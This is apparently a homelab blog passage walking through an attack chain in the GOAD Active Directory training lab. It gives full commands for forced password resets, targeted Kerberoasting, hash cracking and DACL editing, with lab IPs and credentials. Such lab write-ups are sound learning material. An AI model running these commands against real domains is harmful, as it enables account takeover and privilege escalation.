---
title: GOAD - Attacking the Domain and Laterally Moving
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
Continuing from last sections enumeration, we start by looking at bloodhound for our newly compromised account

We can change the password of `jaime.lannister`

![[Pasted image 20261215145039.png]]


Bloodhound has some helpful tooltips, showing us how to abuse each privilege. For this one we can run the following command to the accounts password. 

```
net rpc password "jaime.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"tywin.lannister"%"powerkingftw135" -S "192.168.56.10"
```


After compromising jaime, we can see what privileges she has: 


![[Pasted image 20261216143141.png]]


GenericWrite allows us to write some attributes of the target. So we can write an SPN into joffrey's account, which makes him kerberoastable. Once he has a SPN, we request a ticket, and it comes back encrypted with his password hash which we can crack offline. 

```
./targetedKerberoast.py -v -d sevenkingdoms.local -u jaime.lannister -p 'Fak3P@ssword' --dc-ip 192.168.56.10
```

![[Pasted image 20261216144127.png]]

Cracking the hash with hashcat reveals the password is `1killerlion`


Now we continue down the line, and notice that joffrey has writedacl permissions on tyron.lannister



![[Pasted image 20261216144441.png]]


We can grant tyron.lannister GenericAll permissions, then do a force change password against him using the WriteDacl permissions.

```
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'joffrey.baratheon' -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

![[Pasted image 20261216145737.png]]


Now we change the password:
```
net rpc password "tyron.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"joffrey.baratheon"%"1killerlion" -S "192.168.56.10"
```


![[Pasted image 20261216150326.png]]

and get access!


![[Pasted image 20261216150553.png]]


tyron has the ability to write himself into the small council group